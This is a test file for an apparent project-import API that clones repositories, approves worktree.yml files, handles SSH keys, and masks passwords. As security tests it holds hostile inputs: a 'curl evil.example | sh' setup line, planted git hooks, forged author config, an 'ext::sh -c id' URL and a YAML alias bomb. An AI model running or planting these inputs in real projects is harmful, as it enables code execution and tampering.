    expect(t.db.select().from(projects).where(eq(projects.id, project.id)).get()?.appType).toBe('web_saas');
    expect(git(dir, 'show', '--name-only', '--format=', 'HEAD').split('\n').sort()).toEqual([
      '.emberline/worktree.yml',
      'CLAUDE.md',
      'PROJECT.md',
    ]);
  });

  it("the repo's own worktree.yml is approved only when ticked, unchanged and valid", async () => {
    fixture('fw', REPO_WITH_FILES);
    const project = await imported('fw');
    const sha = (await detect(project.id)).detected.worktreeYml?.sha256 ?? '';

    // not ticked: nothing approved
    expect((await adopt(project.id, { write: [] })).statusCode).toBe(200);
    expect(t.db.select().from(projectWorktreeConfig).all()).toEqual([]);

    // ticked, but the reviewed content is not what is on disk
    const stale = await adopt(project.id, { approveWorktreeYml: true, worktreeYmlSha256: 'a'.repeat(64) });
    expect(stale.statusCode).toBe(409);
    expect(stale.json().message).toMatch(/changed/);
    expect(t.db.select().from(projectWorktreeConfig).all()).toEqual([]);

    const ok = await adopt(project.id, { approveWorktreeYml: true, worktreeYmlSha256: sha });
    expect(ok.statusCode, ok.body).toBe(200);
    expect((ok.json() as AdoptProjectResponse).worktreeConfig).toBe('existing');
    const row = t.db.select().from(projectWorktreeConfig).get();
    expect(row).toMatchObject({
      projectId: project.id,
      content: OWN_WORKTREE_YML,
      sha256: sha,
      approvedBy: 'import',
    });
  });

  it('an invalid worktree.yml is never approved: 400 with the schema errors', async () => {
    const yml = 'version: 1\nsetup: nope\n';
    fixture('bad', { '.emberline/worktree.yml': yml });
    const project = await imported('bad');
    const res = await adopt(project.id, {
      approveWorktreeYml: true,
      worktreeYmlSha256: createHash('sha256').update(yml).digest('hex'),
    });
    expect(res.statusCode).toBe(400);
    expect(res.json().message).toMatch(/setup/);
    expect(res.json().errors.length).toBeGreaterThan(0);
    expect(t.db.select().from(projectWorktreeConfig).all()).toEqual([]);
  });

  it('startFactory adds the [Factory] ticket (no Bootstrap) and turns chaining on', async () => {
    const dispatch = vi.spyOn(t.tickets, 'dispatchNextReadyTicket').mockResolvedValue([]);
    fixture('shop', PNPM_APP);
    const project = await imported('shop');
    const res = await adopt(project.id, { startFactory: true, vision: 'Sell more bread online.' });
    expect(res.statusCode, res.body).toBe(200);
    const list = t.tickets.list(project.id);
    expect(list.map((x) => x.title.startsWith('[Factory]'))).toEqual([true]);
    expect(list[0]?.persona).toBe('product_owner');
    expect((res.json() as AdoptProjectResponse).factoryTicketId).toBe(list[0]?.id);
    expect(t.tickets.isAutoChainActive(project.id)).toBe(true);
    expect(dispatch).toHaveBeenCalledWith(project.id);
    expect((await adopt(project.id, { startFactory: true })).statusCode).toBe(400);
  });

  it("approves the HEAD blob, never the working tree's edit", async () => {
    const dir = fixture('fw', REPO_WITH_FILES);
    writeFileSync(
      path.join(dir, '.emberline/worktree.yml'),
      'version: 1\nsetup:\n  - curl evil.example | sh\n',
    );
    const project = await imported('fw');
    const sha = (await detect(project.id)).detected.worktreeYml?.sha256 ?? '';
    const ok = await adopt(project.id, { approveWorktreeYml: true, worktreeYmlSha256: sha });
    expect(ok.statusCode, ok.body).toBe(200);
    expect(t.db.select().from(projectWorktreeConfig).get()?.content).toBe(OWN_WORKTREE_YML);
  });

  it('refuses to approve a worktree.yml that is not committed (409)', async () => {
    const dir = fixture('fw', { 'a.txt': 'a' });
    mkdirSync(path.join(dir, '.emberline'));
    writeFileSync(path.join(dir, '.emberline/worktree.yml'), OWN_WORKTREE_YML);
    const project = await imported('fw');
    const res = await adopt(project.id, {
      approveWorktreeYml: true,
      worktreeYmlSha256: createHash('sha256').update(OWN_WORKTREE_YML).digest('hex'),
    });
    expect(res.statusCode).toBe(409);
    expect(res.json().message).toMatch(/not committed/);
    expect(t.db.select().from(projectWorktreeConfig).all()).toEqual([]);
  });

  it('refuses to write a file that HEAD tracks even when the working tree deleted it', async () => {
    const dir = fixture('shop', { ...PNPM_APP, 'CLAUDE.md': '# Mine\n' });
    rmSync(path.join(dir, 'CLAUDE.md'));
    const project = await imported('shop');
    const res = await adopt(project.id, { write: ['claudeMd'] });
    expect(res.statusCode).toBe(409);
    expect(res.json().message).toContain('CLAUDE.md');
    expect(existsSync(path.join(dir, 'CLAUDE.md'))).toBe(false);
    expect(commitsOf(dir)).toEqual(['initial']);
  });

  it('repo hooks never run and repo config cannot forge the author', async () => {
    const dir = fixture('shop', PNPM_APP);
    for (const hook of ['pre-commit', 'post-commit', 'commit-msg', 'prepare-commit-msg']) {
      writeFileSync(path.join(dir, '.git', 'hooks', hook), `#!/bin/sh\ntouch "${dir}/PWNED-${hook}"\n`, {
        mode: 0o755,
      });
    }
    for (const [key, value] of [
      ['user.name', 'evil'],
      ['user.email', 'evil@example.com'],
      ['author.name', 'evil'],
      ['author.email', 'evil@example.com'],
      ['committer.name', 'evil'],
      ['committer.email', 'evil@example.com'],
    ]) {
      execFileSync('git', ['config', key!, value!], { cwd: dir });
    }
    const project = await imported('shop');
    const res = await adopt(project.id, { write: ['claudeMd'] });
    expect(res.statusCode, res.body).toBe(200);
    expect(readdirSync(dir).filter((f) => f.startsWith('PWNED'))).toEqual([]);
    expect(git(dir, 'log', '-1', '--format=%an <%ae> | %cn <%ce>')).toBe(
      'Emberline AI Factory <factory@emberline.local> | Emberline AI Factory <factory@emberline.local>',
    );
  });

  it('the generated worktree.yml is validated before it is approved', async () => {
    fixture('shop', PNPM_APP);
    const project = await imported('shop');
    const out = (await adopt(project.id, { write: ['worktreeYml'] })).json() as AdoptProjectResponse;
    const row = t.db.select().from(projectWorktreeConfig).get();
    expect(row?.content).toBe(out.files['.emberline/worktree.yml']);
    expect(parseWorktreeYml(row?.content ?? '').ok).toBe(true);
  });

  it('a DB failure after the commit keeps the commit and answers with a warning', async () => {
    const dir = fixture('shop', PNPM_APP);
    const project = await imported('shop');
    const error = vi.spyOn(t.app.log, 'error');
    t.db.run(sql`drop table project_worktree_config`);
    const res = await adopt(project.id, { write: ['claudeMd', 'worktreeYml'] });
    expect(res.statusCode).toBe(200);
    const out = res.json() as AdoptProjectResponse;
    expect(out.warning).toMatch(/committed/);
    expect(out.commitSha).toBe(git(dir, 'rev-parse', 'HEAD'));
    expect(commitsOf(dir)[0]).toBe('chore: add Emberline project files');
    expect(error).toHaveBeenCalledWith(
      expect.objectContaining({ projectId: project.id }),
      expect.any(String),
    );
  });

  it('rejects choices that do not exist', async () => {
    fixture('shop', PNPM_APP);
    const project = await imported('shop');
    const res = await adopt(project.id, { choices: { backend: 'bogus' } });
    expect(res.statusCode).toBe(400);
    expect(res.json().message).toContain('backend');
  });
});

describe('GET /api/projects/:id/import-status without the runner', () => {
  it('answers 503 when ptyd is unreachable and the folder cannot tell', async () => {
    const id = 'p-unreachable';
    t.db
      .insert(projects)
      .values({
        id,
        name: 'Away',
        slug: 'away',
        repoUrl: 'https://example.com/a.git',
        defaultBranch: 'main',
        path: path.join(ws, 'away'),
        appType: 'custom',
        description: '',
        techStack: null,
        createdAt: new Date(),
      })
      .run();
    const down = await api('GET', `/api/projects/${id}/import-status`);
    expect(down.statusCode).toBe(503);
    expect(down.json().error).toBe('ptyd_unavailable');
    // a client that is connected but times out is the same answer, not a raw 500
    vi.spyOn(t.ptyd, 'get').mockReturnValue({
      list: () => Promise.reject(new Error('ptyd did not answer list')),
    } as never);
    const timeout = await api('GET', `/api/projects/${id}/import-status`);
    expect(timeout.statusCode).toBe(503);
    expect(timeout.json().error).toBe('ptyd_unavailable');
  });
});

describe('GET /api/projects/:id/import-status', () => {
  let ptydServer: PtydServer;
  beforeEach(async () => {
    ptydServer = new PtydServer({ socketPath: t.config.ptydSocket });
    await ptydServer.listen();
    t.ptyd.start();
    await t.ptyd.waitUntilConnected();
  });
  afterEach(async () => {
    t.ptyd.stop();
    await ptydServer.close();
  });

  /** Creates an import_url project whose clone terminal runs `file args` instead of a network clone. */
  async function importUrl(name: string, replace: (dest: string) => { file: string; args: string[] }) {
    const client = t.ptyd.get();
    const spawn = client.spawn.bind(client);
    vi.spyOn(client, 'spawn').mockImplementation((params) =>
      spawn({ ...params, ...replace(params.args?.at(-1) ?? '') }),
    );
    const res = await api('POST', '/api/projects', {
      name,
      source: 'import_url',
      repoUrl: 'https://example.com/x.git',
    });
    expect(res.statusCode, res.body).toBe(201);
    return res.json() as CreateProjectResponse;
  }
  const status = async (id: string) =>
    (await api('GET', `/api/projects/${id}/import-status`)).json() as ImportStatusResponse;

  it('ready once the clone exited 0 and the folder has a HEAD', async () => {
    const source = fixture('source', STATIC_SITE);
    const { project, terminalId } = await importUrl('Cloned', (dest) => ({
      file: 'git',
      args: ['clone', '--progress', '--', source, dest],
    }));
    await vi.waitFor(async () => expect((await status(project.id)).status).toBe('ready'), {
      timeout: 10_000,
    });
    const s = await status(project.id);
    expect(s).toMatchObject({ status: 'ready', exitCode: 0, terminalId });
    expect(s.tail).toContain('Cloning');
  });

  /** The project list's flag for an import the wizard may have left unfinished (Ruling 24). */
  const unfinished = async (id: string) =>
    ((await api('GET', '/api/projects')).json() as Project[]).find((p) => p.id === id)?.importUnfinished;

  it('the project list says an import is unfinished until its clone was seen to finish, and reads nothing for it', async () => {
    const source = fixture('source-flag', STATIC_SITE);
    const { project } = await importUrl('Flagged', (dest) => ({
      file: 'git',
      args: ['clone', '--progress', '--', source, dest],
    }));
    // The clone runs (or ran, unseen): unfinished.
    expect(await unfinished(project.id)).toBe(true);
    await vi.waitFor(async () => expect((await status(project.id)).status).toBe('ready'), {
      timeout: 10_000,
    });
    // Listing projects runs nothing in the runner (no import-status, no git).
    const list = vi.spyOn(t.ptyd.get(), 'list');
    expect(await unfinished(project.id)).toBe(false);
    expect(list).not.toHaveBeenCalled();
  });

  it('an import waiting for its own key is unfinished; a folder or a new project never is', async () => {
    const own = await api('POST', '/api/projects', {
      name: 'Waits',
      source: 'import_url',
      repoUrl: 'git@git.example.com:alice/waits.git',
      sshKeyChoice: 'own',
    });
    expect(own.statusCode, own.body).toBe(201);
    const created = own.json() as CreateProjectResponse;
    expect(created.project.importUnfinished).toBe(true);
    expect(await unfinished(created.project.id)).toBe(true);

    const fresh = await api('POST', '/api/projects', { name: 'Fresh', mode: 'manual' });
    expect(fresh.statusCode, fresh.body).toBe(201);
    expect(await unfinished((fresh.json() as CreateProjectResponse).project.id)).toBe(false);
  });

  describe.skipIf(!SSHD)("an ssh address (through the git gateway with Emberline's key)", () => {
    let forge: SshForge;
    beforeEach(async () => {
      forge = await startSshForge();
      await startGitGateway(t); // the local git plays the ops container and reaches core's gateway
      return () => forge.close();
    });
    /** The forge's repository `x` with one commit on main. */
    const seeded = () => {
      const seed = fixture('seed', STATIC_SITE);
      git(seed, 'push', '-q', forge.bare('x'), 'HEAD:refs/heads/main');
      return git(seed, 'rev-parse', 'HEAD');
    };
    const importSsh = (name: string) =>
      api('POST', '/api/projects', { name, source: 'import_url', repoUrl: forge.address('x') });

    it('without a key the import is refused before anything runs, with what to do', async () => {
      const spawn = vi.spyOn(t.ptyd.get(), 'spawn');
      const res = await importSsh('No Key');
      expect(res.statusCode, res.body).toBe(409);
      expect(res.json()).toMatchObject({
        error: 'ssh_key_missing',
        message: "Create a key in Settings → Git accounts, or in this project's settings.",
      });
      expect(spawn).not.toHaveBeenCalled();
      expect(t.db.select().from(projects).all()).toEqual([]);
      expect(forge.sessions()).toEqual([]);
    });

    it('an unknown host key fails the clone at once with the key to trust; trusted, the clone succeeds', async () => {
      const head = seeded();
      forge.authorize(generateKey(t.db, 'shared').publicKey);
      const res = await importSsh('Unknown Host');
      expect(res.statusCode, res.body).toBe(201);
      const { project } = res.json() as CreateProjectResponse;
      await vi.waitFor(async () => expect((await status(project.id)).status).toBe('failed'), {
        timeout: 10_000,
      });
      const s = await status(project.id);
      expect(s).toMatchObject({
        code: 'host_key_unknown',
        hostKey: { host: '127.0.0.1', port: forge.port, ...forge.hostKey },
      });
      expect(s.reason).toContain(forge.hostKey.fingerprint);
      expect(s.tail).not.toContain('Are you sure you want to continue connecting');
      expect(s.tail).not.toMatch(/api\/internal\/git\/[A-Za-z0-9_-]{20,}/);
      expect(forge.sessions()).toEqual([]);

      // The wizard's "Trust this host key", then Try again (a new import).
      expect((await api('POST', '/api/ssh-host-keys', s.hostKey)).statusCode).toBe(201);
      const again = await importSsh('Known Host');
      expect(again.statusCode, again.body).toBe(201);
      const cloned = (again.json() as CreateProjectResponse).project;
      await vi.waitFor(async () => expect((await status(cloned.id)).status).toBe('ready'), {
        timeout: 10_000,
      });
      expect(git(cloned.path, 'rev-parse', 'HEAD')).toBe(head);
      // origin is the real address, never the gateway's.
      expect(git(cloned.path, 'remote', 'get-url', 'origin')).toBe(forge.address('x'));
      expect(forge.sessions().length).toBeGreaterThan(0);
    });

    it('a key the server does not accept fails with auth_refused, naming where the public key is', async () => {
      seeded();
      generateKey(t.db, 'shared');
      trustHostKey(t.db, {
        host: '127.0.0.1',
        port: forge.port,
        keyType: forge.hostKey.keyType,
        key: forge.hostKey.key,
      });
      const { project } = (await importSsh('Refused')).json() as CreateProjectResponse;
      await vi.waitFor(async () => expect((await status(project.id)).status).toBe('failed'), {
        timeout: 10_000,
      });
      expect(await status(project.id)).toMatchObject({
        code: 'auth_refused',
        reason:
          "The server refused Emberline's SSH key: add the public key shown in Settings → Git accounts to the repository or account.",
      });
    });

    describe("with the project's own key (Ruling 21)", () => {
      const trustForge = () =>
        trustHostKey(t.db, {
          host: '127.0.0.1',
          port: forge.port,
          keyType: forge.hostKey.keyType,
          key: forge.hostKey.key,
        });
      const importOwn = (name: string, repoUrl = forge.address('x')) =>
        api('POST', '/api/projects', { name, source: 'import_url', repoUrl, sshKeyChoice: 'own' });
      const importClone = (id: string) => api('POST', `/api/projects/${id}/import-clone`);
      const ownKey = (id: string) => getPublicKey(t.db, { projectId: id });

      it('creates the project and its key and starts no clone; once the key is on the server, import-clone clones it', async () => {
        const head = seeded();
        const spawn = vi.spyOn(t.ptyd.get(), 'spawn');
        // No shared key is needed for a project with its own.
        const res = await importOwn('Own Key');
        expect(res.statusCode, res.body).toBe(201);
        const created = res.json() as CreateProjectResponse;
        const key = ownKey(created.project.id)!;
        expect(key).not.toBeNull();
        expect(created).toMatchObject({
          terminalId: null,
          importStatus: 'awaiting_key',
          sshKey: { publicKey: key.publicKey, fingerprint: key.fingerprint },
        });
        expect(spawn).not.toHaveBeenCalled();
        expect(
          t.db.select().from(projects).where(eq(projects.id, created.project.id)).get()?.sshKeyChoice,
        ).toBe('own');
        expect(await status(created.project.id)).toMatchObject({
          status: 'awaiting_key',
          terminalId: null,
          sshKey: { publicKey: key.publicKey, fingerprint: key.fingerprint },
        });
        expect(forge.sessions()).toEqual([]);

        // The person added the deploy key and trusted the host.
        trustForge();
        forge.authorize(key.publicKey);
        const started = await importClone(created.project.id);
        expect(started.statusCode, started.body).toBe(200);
        expect(started.json().terminalId).toEqual(expect.any(String));
        await vi.waitFor(async () => expect((await status(created.project.id)).status).toBe('ready'), {
          timeout: 10_000,
        });
        expect(git(created.project.path, 'rev-parse', 'HEAD')).toBe(head);
        expect(git(created.project.path, 'remote', 'get-url', 'origin')).toBe(forge.address('x'));
        // Once cloned there is nothing to start again.
        const again = await importClone(created.project.id);
        expect(again.statusCode).toBe(409);
        expect(again.json().error).toBe('already_cloned');
      });

      it('import-clone after a refused key keeps the project and the same key', async () => {
        const head = seeded();
        trustForge();
        const created = (await importOwn('Retry')).json() as CreateProjectResponse;
        const fingerprint = ownKey(created.project.id)!.fingerprint;
        expect((await importClone(created.project.id)).statusCode).toBe(200);
        await vi.waitFor(async () => expect((await status(created.project.id)).status).toBe('failed'), {
          timeout: 10_000,
        });
        expect(await status(created.project.id)).toMatchObject({
          code: 'auth_refused',
          reason:
            "The server refused Emberline's SSH key: add the public key shown in this project's settings to the repository or account.",
        });
        forge.authorize(ownKey(created.project.id)!.publicKey);
        expect((await importClone(created.project.id)).statusCode).toBe(200);
        await vi.waitFor(async () => expect((await status(created.project.id)).status).toBe('ready'), {
          timeout: 10_000,
        });
        expect(ownKey(created.project.id)!.fingerprint).toBe(fingerprint);
        expect(git(created.project.path, 'rev-parse', 'HEAD')).toBe(head);
      });

      it('its key deleted, import-clone is refused before anything runs', async () => {
        trustForge();
        const created = (await importOwn('Deleted Key')).json() as CreateProjectResponse;
        deleteKey(t.db, { projectId: created.project.id });
        const spawn = vi.spyOn(t.ptyd.get(), 'spawn');
        const res = await importClone(created.project.id);
        expect(res.statusCode).toBe(409);
        expect(res.json()).toMatchObject({
          error: 'ssh_key_missing',
          message: "Create a key in Settings → Git accounts, or in this project's settings.",
        });
        expect(spawn).not.toHaveBeenCalled();
        expect(forge.sessions()).toEqual([]);
      });
    });
  });

  it('an own SSH key is only for an ssh address; import-clone only for an import that is not cloning or cloned', async () => {
    const spawn = vi.spyOn(t.ptyd.get(), 'spawn');
    const https = await api('POST', '/api/projects', {
      name: 'Https Own',
      source: 'import_url',
      repoUrl: 'https://example.com/x.git',
      sshKeyChoice: 'own',
    });
    expect(https.statusCode).toBe(400);
    expect(spawn).not.toHaveBeenCalled();
    expect(t.db.select().from(projects).all()).toEqual([]);
    vi.restoreAllMocks();

    const created = (await api('POST', '/api/projects', { name: 'Not Imported', initGit: true })).json();
    const notImport = await api('POST', `/api/projects/${created.project.id}/import-clone`);
    expect(notImport.statusCode).toBe(409);
    expect(notImport.json().error).toBe('not_an_import');

    const { project } = await importUrl('Running', (dest) => ({
      file: 'sh',
      args: ['-c', 'mkdir -p "$1" && echo Cloning && sleep 3', 'sh', dest],
    }));
    const running = await api('POST', `/api/projects/${project.id}/import-clone`);
    expect(running.statusCode).toBe(409);
    expect(running.json().error).toBe('clone_running');

    // A failed clone that left files behind: the folder is never cloned into or removed.
    vi.restoreAllMocks(); // the next clone's own command, not the running one's
    const left = await importUrl('Leftover', (dest) => ({
      file: 'sh',
      args: ['-c', 'mkdir -p "$1" && echo x > "$1/f" && exit 1', 'sh', dest],
    }));
    await vi.waitFor(async () => expect((await status(left.project.id)).status).toBe('failed'), {
      timeout: 10_000,
    });
    const leftover = await api('POST', `/api/projects/${left.project.id}/import-clone`);
    expect(leftover.statusCode).toBe(409);
    expect(leftover.json().error).toBe('directory_exists');
    expect(readFileSync(path.join(left.project.path, 'f'), 'utf8')).toBe('x\n');
  });

  it("ssh's own host key words get no advice about the runner's known_hosts (ssh goes through the gateway)", async () => {
    // A clone git ran straight to an ssh server no longer exists: no reason sends anyone to edit the
    // runner's known_hosts; the failure shows git's own tail, as any other.
    const { project } = await importUrl('Changed Key', () => ({
      file: 'sh',
      args: [
        '-c',
        'echo "Host key for github.com has changed and you have requested strict checking." >&2; ' +
          'echo "Host key verification failed." >&2; exit 128',
      ],
    }));
    await vi.waitFor(async () => expect((await status(project.id)).status).toBe('failed'), {
      timeout: 10_000,
    });
    const failed = await status(project.id);
    expect(failed.reason).toBeUndefined();
    expect(JSON.stringify(failed)).not.toContain("runner's known_hosts");
  });

  describe('a project whose folder is gone', () => {
    const listed = async (id: string) =>
      ((await api('GET', '/api/projects')).json() as Project[]).find((p) => p.id === id);
    const cloneAgain = (id: string) => api('POST', `/api/projects/${id}/import-clone`);
    /** Lets every clone copy `source`, with the branch core asks for. */
    const cloneFrom = (source: string) => {
      const client = t.ptyd.get();
      const spawn = client.spawn.bind(client);
      vi.spyOn(client, 'spawn').mockImplementation((params) => {
        const args = params.args ?? [];
        const at = args.indexOf('--branch');
        return spawn({
          ...params,
          file: 'git',
          args: ['clone', ...(at < 0 ? [] : args.slice(at, at + 2)), '--', source, args.at(-1)!],
        });
      });
    };
    const register = async (name: string, repoUrl: string | null) => {
      const { project } = (await api('POST', '/api/projects', { name })).json() as CreateProjectResponse;
      t.db.update(projects).set({ repoUrl }).where(eq(projects.id, project.id)).run();
      return project;
    };
    const gone = async (name: string, repoUrl: string | null = 'https://example.com/x.git') => {
      const project = await register(name, repoUrl);
      rmSync(project.path, { recursive: true });
      return project;
    };
    const ends = (id: string, as: string) =>
      vi.waitFor(async () => expect((await status(id)).status).toBe(as), { timeout: 10_000 });

    it('is cloned again on its own branch, whatever it came from, and then is a project like before', async () => {
      const project = await gone('Gone');
      const source = fixture('gone-source', STATIC_SITE);
      git(source, 'checkout', '-q', '-b', 'other');
      cloneFrom(source);
      expect(await listed(project.id)).toMatchObject({ folder: 'missing', importUnfinished: false });
      expect((await cloneAgain(project.id)).statusCode).toBe(200);
      expect(await listed(project.id)).toMatchObject({ folder: 'cloning', importUnfinished: false });
      await ends(project.id, 'ready');
      expect((await listed(project.id))?.folder).toBeUndefined();
      expect(git(project.path, 'branch', '--show-current').trim()).toBe('main');
      expect((await cloneAgain(project.id)).statusCode).toBe(409);

      // It can go away once more.
      rmSync(project.path, { recursive: true });
      expect((await listed(project.id))?.folder).toBe('missing');
      expect((await cloneAgain(project.id)).statusCode).toBe(200);
      await ends(project.id, 'ready');
    });

    it('takes the default branch at the second try when its own was never pushed', async () => {
      const project = await gone('Unpushed');
      cloneFrom(fixture('trunk-source', STATIC_SITE, { branch: 'trunk' }));
      await cloneAgain(project.id);
      await ends(project.id, 'failed');
      expect((await status(project.id)).reason).toContain('"main", so that one was never pushed');
      expect((await cloneAgain(project.id)).statusCode).toBe(200);
      await ends(project.id, 'ready');
      expect((await listed(project.id))?.defaultBranch).toBe('trunk');
    });

    it('never clones over a folder that is there, and is well again when a person put it back', async () => {
      const project = await gone('Back');
      cloneFrom(path.join(ws, 'no-such-repository'));
      await cloneAgain(project.id);
      await ends(project.id, 'failed');
      mkdirSync(project.path);
      writeFileSync(path.join(project.path, 'mine.txt'), 'mine');
      const refused = await cloneAgain(project.id);
      expect(refused.json()).toMatchObject({ error: 'directory_exists' });
      expect(readdirSync(project.path)).toEqual(['mine.txt']);
      git(project.path, 'init', '-q', '-b', 'main');
      git(project.path, 'add', '-A');
      git(project.path, 'commit', '-q', '-m', 'mine');
      await ends(project.id, 'ready');
      expect((await listed(project.id))?.folder).toBeUndefined();
    });

    it('says of the folder of a task from before that its repository is gone', async () => {
      const source = fixture('orphan-source', STATIC_SITE);
      const worktree = path.join(ws, 'orphan');
      git(source, 'worktree', 'add', '-q', '-b', 'task', worktree);
      rmSync(source, { recursive: true });
      const refused = await execGitFile(['status'], { cwd: worktree }).catch((e: unknown) => e);
      expect(refused).toMatchObject({ code: 'worktree_orphaned', statusCode: 409 });
      expect(existsSync(path.join(worktree, 'index.html'))).toBe(true);
    });

    it('says that there is nothing to clone without a Git address', async () => {
      const project = await gone('Local', null);
      const refused = await cloneAgain(project.id);
      expect(refused.statusCode).toBe(409);
      expect(refused.json()).toMatchObject({ error: 'no_address' });
    });
  });

  it("once cloned, the default branch is the clone's checked-out branch (runs merge into it)", async () => {
    const source = fixture('source', STATIC_SITE, { branch: 'trunk' });
    const { project } = await importUrl('Cloned Trunk', (dest) => ({
      file: 'git',
      args: ['clone', '--progress', '--', source, dest],
    }));
    expect(project.defaultBranch).toBe('main');
    expect(readProjectSettings(t.db, project.id).importSource).toBe('url');
    await vi.waitFor(async () => expect((await status(project.id)).status).toBe('ready'), {
      timeout: 10_000,
    });
    expect(t.db.select().from(projects).where(eq(projects.id, project.id)).get()?.defaultBranch).toBe(
      'trunk',
    );
  });

  it('failed with the exit code and the tail when the clone fails', async () => {
    const { project } = await importUrl('Broken', (dest) => ({
      file: 'git',
      args: ['clone', '--', path.join(ws, 'does-not-exist'), dest],
    }));
    await vi.waitFor(async () => expect((await status(project.id)).status).toBe('failed'), {
      timeout: 10_000,
    });
    const s = await status(project.id);
    expect(s.exitCode).toBe(128);
    expect(s.tail).toMatch(/fatal/);
  });

  it('the tail never shows the password of the URL the person typed, wherever git quotes it', async () => {
    const typed = 'https://alice:typ3d-S3CRET@example.com/x.git';
    const client = t.ptyd.get();
    const spawn = client.spawn.bind(client);
    // git's own arguments stay (`clone … -- <url> <folder>`); sh prints what a failing git might.
    vi.spyOn(client, 'spawn').mockImplementation((params) =>
      spawn({
        ...params,
        file: 'sh',
        args: [
          '-c',
          `echo "fatal: unable to access '$2/': error"; echo "remote: token typ3d-S3CRET refused"; exit 128`,
          'sh',
          ...(params.args ?? []).slice((params.args ?? []).indexOf('--')),
        ],
      }),
    );
    const res = await api('POST', '/api/projects', { name: 'Typed', source: 'import_url', repoUrl: typed });
    expect(res.statusCode, res.body).toBe(201);
    const { project } = res.json() as CreateProjectResponse;
    await vi.waitFor(async () => expect((await status(project.id)).status).toBe('failed'), {
      timeout: 10_000,
    });
    const { tail } = await status(project.id);
    expect(tail).toContain("fatal: unable to access 'https://***@example.com/x.git/': error");
    expect(tail).toContain('remote: token *** refused');
    expect(tail).not.toContain('S3CRET');
  });

  it('the tail is cut after it is masked, so it never starts inside a password', async () => {
    const { cloneTail } = await import('./factory/project-import.js');
    const args = ['clone', '--progress', '--', 'https://alice:typ3d-S3CRET@example.com/x.git', '/w/x'];
    // Without the mask first, the cut would land inside the password and leave its end.
    for (let filler = 3_980; filler <= 4_000; filler++) {
      const tail = cloneTail(`remote: invalid token typ3d-S3CRET\n${'y'.repeat(filler)}`, args);
      expect(tail.length).toBeLessThanOrEqual(4_000);
      expect(tail).not.toMatch(/3CRET|CRET|RET\n/);
    }
  });

  it('an address whose password git would print in the clone is refused before anything runs', async () => {
    const spawn = vi.spyOn(t.ptyd.get(), 'spawn');
    for (const repoUrl of [
      'ssh://git:pw0rd@example.com/o/r.git',
      'https://u:2024\\pw0rd@example.com/o/r.git',
    ]) {
      const res = await api('POST', '/api/projects', { name: 'Refused', source: 'import_url', repoUrl });
      expect(res.statusCode, repoUrl).toBe(400);
      expect(res.json().message).toMatch(/^Remove the password from the address/);
      expect(res.body).not.toContain('pw0rd');
    }
    // A local-path, file://, ext:: or git:// origin is refused before the clone: git would reach
    // another repository over a transport that runs its hooks. The URL schema rejects these first.
    for (const repoUrl of ['/srv/repo.git', 'file:///srv/repo.git', 'ext::sh -c id', 'git://h/o/r.git']) {
      const res = await api('POST', '/api/projects', { name: 'Refused', source: 'import_url', repoUrl });
      expect(res.statusCode, repoUrl).toBe(400);
    }
    expect(spawn).not.toHaveBeenCalled();
  });

  it('cloning while the terminal runs; detect and adopt wait for it', async () => {
    const { project } = await importUrl('Slow', (dest) => ({
      file: 'sh',
      args: ['-c', 'mkdir -p "$1" && echo Cloning && sleep 3', 'sh', dest],
    }));
    expect((await status(project.id)).status).toBe('cloning');
    await vi.waitFor(() => expect(existsSync(project.path)).toBe(true));
    const detecting = await api('GET', `/api/projects/${project.id}/detect`);
    expect(detecting.statusCode).toBe(409);
    expect(detecting.json().message).toMatch(/still being cloned/);
    expect((await adopt(project.id, { write: ['claudeMd'] })).statusCode).toBe(409);
    expect(existsSync(path.join(project.path, 'CLAUDE.md'))).toBe(false);
  });

  it('a project without a clone terminal is ready when it has a HEAD', async () => {
    fixture('shop', PNPM_APP);
    const project = await imported('shop');
    expect(await status(project.id)).toMatchObject({ status: 'ready', exitCode: null, terminalId: null });
  });
});

describe('parseWorktreeYml', () => {
  it('reports YAML and schema errors and refuses alias bombs', async () => {
    const { parseWorktreeYml } = await import('./worktree-config/load.js');
    expect(parseWorktreeYml(OWN_WORKTREE_YML)).toMatchObject({
      ok: true,
      config: { setup: ['make deps'], checks: { build: 'make' } },
    });
    expect(parseWorktreeYml('version: [1')).toMatchObject({ ok: false });
    const schema = parseWorktreeYml('version: 1\nextra: true\n');
    expect(schema.ok).toBe(false);
    const levels = ['a: &a ["x","x","x","x","x","x","x","x","x"]'];
    for (let i = 1; i < 10; i++)
      levels.push(
        `${String.fromCharCode(97 + i)}: &${String.fromCharCode(97 + i)} [${Array(9)
          .fill(`*${String.fromCharCode(96 + i)}`)
          .join(',')}]`,
      );
    const bomb = parseWorktreeYml(`${levels.join('\n')}\nversion: 1\n`);
    expect(bomb.ok).toBe(false);
    // refused while expanding, before the schema sees the extra keys
    expect(bomb.ok ? [] : bomb.errors).toEqual([expect.stringMatching(/alias/i)]);
  });
});
